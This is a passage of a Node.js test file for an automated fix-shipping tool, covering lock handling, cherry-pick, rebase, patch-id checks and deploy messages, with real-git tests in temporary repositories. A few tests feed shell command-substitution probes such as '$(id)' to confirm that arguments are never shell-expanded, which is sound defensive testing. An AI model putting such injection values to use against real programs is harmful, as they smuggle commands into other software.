        [`shipping pid 31337 step land pushed ${NEW}`, `#7 didn't ship: interrupted during land. Pushed to main as ${NEW.slice(0, 7)} but landing may not have finished. ${HINT}.`],
    ]) {
        const w = world({ rows: [approved({ status: 'shipping', result }), approved({ id: 8 })], lockHeld: 'autofix-7 by autofix-apply pid 31337 at 2026-11-28T00:00:00Z\n' });
        w.run.state.worktrees.add(WT);
        w.run.state.branches.add(shipBranchOf(7));
        w.fs.links.set(`${WT}/node_modules`, '/prod/node_modules');
        assert.equal(await applyNext(w.deps), 'failed');
        assert.ok(!has(w, /push|cherry-pick|rebase|deploy\.sh|^node /), 'nothing is retried');
        assert.equal(w.fs.dirs.has(LOCK), false, 'our dead run\'s lock is removed');
        assert.equal(w.fs.links.size, 0);
        assert.equal(w.run.state.worktrees.size, 0);
        assert.equal(w.run.state.branches.size, 0);
        assert.equal(w.rows[0].status, 'failed');
        assert.match(w.rows[0].result, /^interrupted: /);
        assert.equal(w.rows[1].status, 'approved', 'the next approval waits for the next run');
        assert.equal(w.sent[0].text, text);
    }
});

test('a stale shipping row leaves a lock held by someone else, or by a live applier, alone', async () => {
    const other = 'my-change by agent pid 31337 at 2026-11-28T00:00:00Z\n';
    const w = world({ rows: [approved({ status: 'shipping', result: 'shipping pid 31337 step lock' })], lockHeld: other });
    assert.equal(await applyNext(w.deps), 'failed');
    assert.equal(w.fs.files.get(`${LOCK}/owner`), other);
    const live = 'autofix-7 by autofix-apply pid 555 at 2026-11-28T00:00:00Z\n';
    const w2 = world({ rows: [approved({ status: 'shipping', result: 'shipping pid 31337 step lock' })], lockHeld: live, isAlive: (pid) => pid === 555 });
    assert.equal(await applyNext(w2.deps), 'failed');
    assert.equal(w2.fs.files.get(`${LOCK}/owner`), live);
});

test('a shipping row whose applier is still alive is left alone', async () => {
    const w = world({ rows: [approved({ status: 'shipping', result: 'shipping pid 31337 step tests' }), approved({ id: 8 })], isAlive: (pid) => pid === 31337 });
    assert.equal(await applyNext(w.deps), 'idle');
    assert.equal(w.run.calls.length, 0);
    assert.equal(w.rows[0].status, 'shipping');
    assert.equal(w.rows[1].status, 'approved');
    assert.equal(w.sent.length, 0);
});

test('a failed send does not change the outcome', async () => {
    const w = world();
    w.deps.send = async () => { throw new Error('discord down'); };
    assert.equal(await applyNext(w.deps), 'shipped');
    assert.equal(w.rows[0].status, 'shipped');
});

// ---- real git, real files, a local "Forgejo": the commands themselves work (no network, nothing outside a temp dir)

const GENV = { ...process.env, GIT_CONFIG_GLOBAL: '/dev/null', GIT_CONFIG_NOSYSTEM: '1' };
const sh = (dir, ...a) => execFileSync('git', ['-C', dir, ...a], { encoding: 'utf8', env: GENV }).trim();
function put(dir, rel, text) {
    mkdirSync(dirname(join(dir, rel)), { recursive: true });
    writeFileSync(join(dir, rel), text);
}
const A1 = 'export const a = 1;\n// 1\n// 2\n// 3\n// 4\n';
const A2 = 'export const a = 2;\n// 1\n// 2\n// 3\n// 4\n';
function realWorld({ fixA = A2 } = {}) {
    const root = mkdtempSync(join(tmpdir(), 'autofix-apply-'));
    const origin = join(root, 'origin.git');
    execFileSync('git', ['init', '-q', '--bare', '-b', 'main', origin], { env: GENV });
    const seed = join(root, 'seed');
    execFileSync('git', ['init', '-q', '-b', 'main', seed], { env: GENV });
    sh(seed, 'config', 'user.email', 't@t');
    sh(seed, 'config', 'user.name', 't');
    put(seed, 'core/a.js', A1);
    put(seed, 'core/b.js', 'export const b = 1;\n');
    put(seed, 'scripts/deploy.sh', `#!/bin/sh\necho "land: $2 is in production as ${TAG}" >&2\n`);
    execFileSync('chmod', ['+x', join(seed, 'scripts/deploy.sh')]);
    // stand-ins for the two gates the applier runs before the push (the real ones scan / parse the whole repo)
    put(seed, 'scripts/internal-git/scan-check.sh', '#!/bin/sh\necho "scan-check: clean (0 known findings, 0 new)"\n');
    put(seed, 'scripts/publish/syntax-check.mjs', "process.stdout.write('syntax ok\\n');\n");
    sh(seed, 'add', '-A');
    sh(seed, 'commit', '-qm', 'base');
    sh(seed, 'push', '-q', origin, 'main');
    const prod = join(root, 'prod');
    execFileSync('git', ['clone', '-q', origin, prod], { env: GENV });
    sh(prod, 'config', 'user.email', 'p@p');
    sh(prod, 'config', 'user.name', 'p');
    // the cfautofix clone and its fix branch (one commit with a test)
    const clone = join(root, 'clone');
    execFileSync('git', ['clone', '-q', origin, clone], { env: GENV });
    sh(clone, 'config', 'user.email', 'c@c');
    sh(clone, 'config', 'user.name', 'c');
    sh(clone, 'checkout', '-q', '-b', 'autofix-20261127-1');
    put(clone, 'core/a.js', fixA);
    put(clone, 'tests/a.test.js', "import test from 'node:test';\nimport assert from 'node:assert/strict';\nimport { a } from '../core/a.js';\ntest('a', () => assert.equal(a, 2));\n");
    sh(clone, 'add', '-A');
    sh(clone, 'commit', '-qm', 'fix a');
    const sha = sh(clone, 'rev-parse', 'HEAD');
    // meanwhile main moves on (another file)
    put(seed, 'core/b.js', 'export const b = 2;\n');
    sh(seed, 'commit', '-qam', 'other');
    sh(seed, 'push', '-q', origin, 'main');
    return { root, origin, seed, prod, clone, sha, bare: join(root, 'fixes.git'), scratch: join(root, 'scratch'), lockDir: join(root, 'agent-ship.lock') };
}
const realRow = (w) => approved({ sha: w.sha, files: JSON.stringify(['core/a.js', 'tests/a.test.js']), tests: JSON.stringify(['tests/a.test.js']) });
const realDeps = (w, rows, extra = {}) => ({
    db: fakeDb(rows), run: runCommand, send: async () => {}, prodRepo: w.prod, bare: w.bare, lockDir: w.lockDir,
    scratch: w.scratch, env: { ...GENV }, log: () => {}, ...extra,
});

test('real git: an approved fix is cherry-picked, tested, rebased and pushed to main as one fast-forward commit', async () => {
    const w = realWorld();
    try {
        mkdirSync(w.scratch);
        const imp = await importFix({ clone: w.clone, bare: w.bare, prodRepo: w.prod, branch: 'autofix-20261127-1', sha: w.sha, uploadPack: plainUploadPack(w.clone) });
        assert.equal(imp.ok, true);
        const rows = [realRow(w)];
        const sent = [];
        // main moves once more while the fix runs its tests
        const run = async (cmd, args, opts) => {
            if (cmd === 'git' && args[1] === worktreeOf(7, w.scratch) && args.includes('fetch') && args.includes('origin')) {
                put(w.seed, 'core/c.js', 'export const c = 1;\n');
                sh(w.seed, 'add', '-A');
                sh(w.seed, 'commit', '-qm', 'third');
                sh(w.seed, 'push', '-q', w.origin, 'main');
            }
            return runCommand(cmd, args, opts);
        };
        const out = await applyNext(realDeps(w, rows, { run, send: async (row, text) => sent.push(text) }));
        assert.equal(out, 'shipped', rows[0].result);
        const mainLog = sh(w.origin, 'log', '--format=%s', 'main').split('\n');
        assert.equal(mainLog[0], 'fix a');
        assert.deepEqual(mainLog.slice(1).sort(), ['base', 'other', 'third'].sort());
        assert.equal(sh(w.origin, 'show', 'main:core/a.js'), A2.trim());
        assert.equal(sh(w.origin, 'show', 'main:core/c.js'), 'export const c = 1;', 'rebased onto the main that moved during the tests');
        assert.equal(sent[0], `Shipped #7 (${TAG}).`);
        assert.equal(rows[0].status, 'shipped');
        assert.equal(existsSync(w.lockDir), false);
        assert.equal(existsSync(worktreeOf(7, w.scratch)), false);
        assert.equal(sh(w.prod, 'branch', '--list', shipBranchOf(7)), '');
        assert.equal(sh(w.prod, 'worktree', 'list', '--porcelain').includes('autofix-7'), false);
        assert.equal(existsSync(join(w.prod, 'node_modules')), false, 'the link target was never created or touched');
    } finally {
        rmSync(w.root, { recursive: true, force: true });
    }
});

test('real git: a fix whose test is red on current main is not pushed and everything is cleaned up', async () => {
    const w = realWorld();
    try {
        mkdirSync(w.scratch);
        put(w.prod, 'node_modules/.keep', '');
        assert.equal((await importFix({ clone: w.clone, bare: w.bare, prodRepo: w.prod, branch: 'autofix-20261127-1', sha: w.sha, uploadPack: plainUploadPack(w.clone) })).ok, true);
        // main changes what the fix's test imports, so the test goes red after the cherry-pick
        put(w.seed, 'core/a.js', `${A1}if (a === 2) throw new Error('main says no');\n`);
        sh(w.seed, 'commit', '-qam', 'main grows a');
        sh(w.seed, 'push', '-q', w.origin, 'main');
        const before = sh(w.origin, 'rev-parse', 'main');
        const rows = [realRow(w)];
        assert.equal(await applyNext(realDeps(w, rows)), 'failed');
        assert.match(rows[0].result, /^tests: its tests failed on current main/);
        assert.match(rows[0].result, /^# fail 1$/m);
        assert.equal(sh(w.origin, 'rev-parse', 'main'), before, 'main untouched');
        assert.equal(existsSync(w.lockDir), false);
        assert.equal(existsSync(worktreeOf(7, w.scratch)), false);
        assert.equal(existsSync(join(w.prod, 'node_modules/.keep')), true, 'the link target survived');
        assert.ok(lstatSync(join(w.prod, 'node_modules')).isDirectory());
        assert.equal(readFileSync(join(w.prod, 'core/a.js'), 'utf8'), A1, 'the production checkout is untouched');
        assert.equal(sh(w.prod, 'status', '--porcelain', '--untracked-files=no'), '');
    } finally {
        rmSync(w.root, { recursive: true, force: true });
    }
});

test('real git: main already holds part of the fix, so the clean cherry-pick would ship only half: failed, nothing pushed', async () => {
    const four = (s) => s.replace('// 4', '// four');
    const w = realWorld({ fixA: four(A2) }); // the fix changes line 1 and line 5 of core/a.js
    try {
        mkdirSync(w.scratch);
        assert.equal((await importFix({ clone: w.clone, bare: w.bare, prodRepo: w.prod, branch: 'autofix-20261127-1', sha: w.sha, uploadPack: plainUploadPack(w.clone) })).ok, true);
        put(w.seed, 'core/a.js', four(A1)); // main already made the line-5 change
        sh(w.seed, 'commit', '-qam', 'main has half');
        sh(w.seed, 'push', '-q', w.origin, 'main');
        const before = sh(w.origin, 'rev-parse', 'main');
        const rows = [realRow(w)];
        const sent = [];
        assert.equal(await applyNext(realDeps(w, rows, { send: async (row, text) => sent.push(text) })), 'failed', rows[0].result);
        assert.match(rows[0].result, /^verify: it changed while being put on current main/);
        assert.equal(sent[0], "#7 didn't ship: verify. It changed while being put on current main.");
        assert.equal(sh(w.origin, 'rev-parse', 'main'), before, 'nothing pushed');
        assert.equal(existsSync(w.lockDir), false);
        assert.equal(existsSync(worktreeOf(7, w.scratch)), false);
        assert.equal(sh(w.prod, 'branch', '--list', shipBranchOf(7)), '');
    } finally {
        rmSync(w.root, { recursive: true, force: true });
    }
});

/** One base commit and one child commit per variant, all in a fresh repo; returns the patch ids of base..child. */
async function idsOf(variants, { file = 'x.bin', base = Buffer.from('base\n'), patchArgs } = {}) {
    const root = mkdtempSync(join(tmpdir(), 'autofix-apply-pid-'));
    try {
        execFileSync('git', ['init', '-q', '-b', 'main', root], { env: GENV });
        sh(root, 'config', 'user.email', 't@t');
        sh(root, 'config', 'user.name', 't');
        writeFileSync(join(root, file), base);
        sh(root, 'add', '-A');
        sh(root, 'commit', '-qm', 'base');
        const b = sh(root, 'rev-parse', 'HEAD');
        const ids = [];
        for (const [i, content] of variants.entries()) {
            sh(root, 'checkout', '-q', '-b', `v${i}`, b);
            writeFileSync(join(root, file), content);
            sh(root, 'commit', '-qam', `v${i}`);
            const c = sh(root, 'rev-parse', 'HEAD');
            if (patchArgs) {
                const diff = execFileSync('git', ['-C', root, 'diff', '-U0', '--no-renames', b, c], { env: GENV });
                ids.push(execFileSync('git', ['-C', root, 'patch-id', ...patchArgs], { input: diff, env: GENV }).toString().split(' ')[0]);
            } else {
                const r = await diffPatchId({ cwd: root, from: b, to: c, env: GENV });
                assert.equal(r.ok, true, r.reason);
                ids.push(r.id);
            }
        }
        return ids;
    } finally {
        rmSync(root, { recursive: true, force: true });
    }
}

test('diffPatchId (real git): indentation, a missing final newline, Latin-1 bytes and binary content after a NUL all count', async () => {
    const py = (indent) => Buffer.from(`def f():\n${indent}return 1\n`);
    const cases = [
        ['indent', [py('    '), py('  '), py('')], 'f.py', Buffer.from('def f():\n')],
        ['final newline', [Buffer.from('y\n'), Buffer.from('y')], 'y.txt', Buffer.from('x\n')],
        ['latin-1', [Buffer.from([0x63, 0x61, 0x66, 0xe9, 0x0a]), Buffer.from([0x63, 0x61, 0x66, 0xe8, 0x0a])], 'l.txt', Buffer.from('x\n')],
        ['binary after NUL', [Buffer.from('CD\0two'), Buffer.from('CD\0three')], 'b.bin', Buffer.from('CD\0one')],
    ];
    for (const [name, variants, file, base] of cases) {
        const ids = await idsOf(variants, { file, base });
        assert.equal(new Set(ids).size, ids.length, `${name}: every variant has its own id (${ids.join(' ')})`);
    }
    // the weaker id this replaced really did collide on the first case
    const stable = await idsOf([py('    '), py('  ')], { file: 'f.py', base: Buffer.from('def f():\n'), patchArgs: ['--stable'] });
    assert.equal(stable[0], stable[1], 'sanity: --stable ignores indentation');
    // and the same change gets the same id
    const same = await idsOf([py('    '), py('    ')], { file: 'f.py', base: Buffer.from('def f():\n') });
    assert.equal(same[0], same[1]);
});

test('real git: main changed another part of the same file, the fix still ships (same patch id on a different base)', async () => {
    const w = realWorld();
    try {
        mkdirSync(w.scratch);
        assert.equal((await importFix({ clone: w.clone, bare: w.bare, prodRepo: w.prod, branch: 'autofix-20261127-1', sha: w.sha, uploadPack: plainUploadPack(w.clone) })).ok, true);
        put(w.seed, 'core/a.js', `${A1}export const tail = 1;\n`);
        sh(w.seed, 'commit', '-qam', 'main grows a elsewhere');
        sh(w.seed, 'push', '-q', w.origin, 'main');
        const rows = [realRow(w)];
        assert.equal(await applyNext(realDeps(w, rows)), 'shipped', rows[0].result);
        assert.equal(sh(w.origin, 'show', 'main:core/a.js'), `${A2}export const tail = 1;`);
    } finally {
        rmSync(w.root, { recursive: true, force: true });
    }
});

test('runCommand: raw returns stdout bytes undecoded', async () => {
    const r = await runCommand('printf', ['caf\\351\\n'], { raw: true });
    assert.ok(Buffer.isBuffer(r.stdout));
    assert.deepEqual([...r.stdout], [0x63, 0x61, 0x66, 0xe9, 0x0a]);
});

test('runCommand: stdin input reaches the command without a shell', async () => {
    const r = await runCommand('cat', [], { input: 'a $(id) `id`\n' });
    assert.equal(r.stdout, 'a $(id) `id`\n');
});

test('runCommand: no shell, exit codes, timeouts kill the process group', async () => {
    const r = await runCommand('sh', ['-c', 'echo out; echo err >&2; exit 3']);
    assert.deepEqual([r.code, r.stdout.trim(), r.stderr.trim()], [3, 'out', 'err']);
    const lit = await runCommand('echo', ['$(id); `id`']);
    assert.equal(lit.stdout.trim(), '$(id); `id`', 'arguments are never shell-expanded');
    const t0 = Date.now();
    const slow = await runCommand('sh', ['-c', 'sleep 30 & sleep 30'], { timeoutMs: 300 });
    assert.equal(slow.timedOut, true);
    assert.notEqual(slow.code, 0);
    assert.ok(Date.now() - t0 < 5000);
    const missing = await runCommand('/nonexistent/bin', []);
    assert.notEqual(missing.code, 0);
});

test('a fix that waits for the next combined deploy says so, and never names an older deploy as its own', async () => {
    const sha = NEW.slice(0, 7);
    const w = world({ over: { 'deploy\\.sh land ': () => ({ code: 0, stdout: '', stderr: `land: round 1: main ${sha}, 3 commit(s) since ${TAG}\nland: ${sha} is queued: live from 10:41 UTC, in one restart with whatever else is ready (cron train). Urgent: scripts/deploy.sh land ${sha} --now\n` }) } });
    assert.equal(await applyNext(w.deps), 'shipped');
    assert.deepEqual(w.sent.map((m) => m.text), ['Shipped #7: tested, and live from 10:41 UTC with the next deploy.']);
    assert.match(w.rows[0].result, /queued, live from 10:41 UTC/);
    assert.ok(!w.rows[0].result.includes(TAG));
});
